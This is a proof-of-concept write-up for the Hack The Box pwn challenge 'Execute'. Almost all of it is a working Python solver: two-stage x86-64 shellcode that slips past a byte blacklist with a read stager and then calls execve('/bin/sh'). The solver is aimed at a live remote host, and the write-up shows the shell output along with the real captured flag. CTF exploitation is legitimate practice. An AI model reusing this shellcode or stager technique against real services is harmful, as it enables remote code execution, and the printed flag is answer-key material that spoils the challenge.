# Execute :  POC.md
## Proof of Concept

### Flag
`HTB{627a1c37099baa54ef3b750fab38910b}`

### Working Exploit
**File:** `/home/scop/Documents/htb-execute/solve.py`

```python
#!/usr/bin/env python3
"""
HTB "Execute" :  remote solver.
Two-stage stager: the blacklist only guards the first read(0, buf, 60); our
first stage re-reads a second, unrestricted payload via its own read() and
jumps to it on the executable stack.

Stage 1 (34 B, blacklist-clean):
    read(0, rsp+0x80, 0x1000); add rsp,0x80; jmp rsp
Stage 2 (27 B, unrestricted):
    execve("/bin/sh", 0, 0)
"""
import socket, time, sys, select

STAGE1 = bytes.fromhex(
    "b800000000"            # mov eax, 0        (read)
    "bf00000000"            # mov edi, 0        (stdin)
    "488db42480000000"      # lea rsi, [rsp+0x80]
    "ba00100000"            # mov edx, 0x1000
    "0f05"                  # syscall
    "4881c480000000"        # add rsp, 0x80
    "ffe4"                  # jmp rsp
)

STAGE2 = bytes.fromhex(
    "31c0"                  # xor eax, eax
    "48bbd19d9691d08c97ff"  # mov rbx, 0xff978cd091969dd1
    "48f7db"                # neg rbx  -> "/bin/sh\0"
    "53"  "54"  "5f"  "99"  "52"  "57"  "54"  "5e"
    "b03b"                  # mov al, 0x3b (execve)
    "0f05"                  # syscall
)

BLACKLIST = set(bytes.fromhex("3b5462696e7368f6d2c05fc9666c6167"))
assert not [b for b in STAGE1 if b in BLACKLIST], "stage1 has blacklisted bytes!"
assert len(STAGE1) <= 60

def recv_until(sock, timeout=0.6, want=None):
    data = b""; end = time.time() + timeout
    while time.time() < end:
        r, _, _ = select.select([sock], [], [], 0.05)
        if r:
            try: c = sock.recv(4096)
            except OSError: break
            if not c: break
            data += c
            if want is not None and want in data: break
    return data

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "154.57.164.75"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 30983
    command = sys.argv[3] if len(sys.argv) > 3 else "cat flag.txt"

    s = socket.create_connection((host, port), timeout=10)
    recv_until(s, 1.0, b"hungry")

    s.sendall(STAGE1)          # main read() consumes only this (clean, <=60)
    time.sleep(1.5)            # remote reaches its own read() and blocks
    s.sendall(STAGE2)          # consumed by stage1's read() (unchecked)

    time.sleep(0.8)
    s.sendall((command + "\n").encode())
    sys.stdout.write(recv_until(s, 3.0).decode(errors="replace"))
    s.close()

if __name__ == "__main__":
    main()
```

### Execution
```bash
cd /home/scop/Documents/htb-execute
python3 solve.py 154.57.164.75 30983 "id; cat flag.txt"
```

**Output:**
```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
HTB{627a1c37099baa54ef3b750fab38910b}
```

### Verification
- Stage 1 (34 B) contains **zero** blacklist bytes (`assert` in the solver enforces this) and is ≤ 60 bytes, so `main`'s `read` + `check` pass.
- Stage 1's own `read(0, rsp+0x80, 0x1000)` pulls Stage 2 (27 B) from the socket; Stage 2 is **not** re-checked, so its `0x3b`/`/bin/sh` bytes are fine.
- `execve("/bin/sh", 0, 0)` yields a shell as `ctf` (uid 1000); `cat flag.txt` returns the real flag from `/home/ctf/flag.txt`.
- Reproduced twice against the live target with identical output.

### Required Dependencies
- `python3` (standard library only)

### Local test (optional)
The extracted local binary runs the same exploit; its `flag.txt` is a placeholder (`HTB{f4k3_fl4g_4_t35t1ng}`). Verify the shell locally first, then point `solve.py` at the remote host/port.
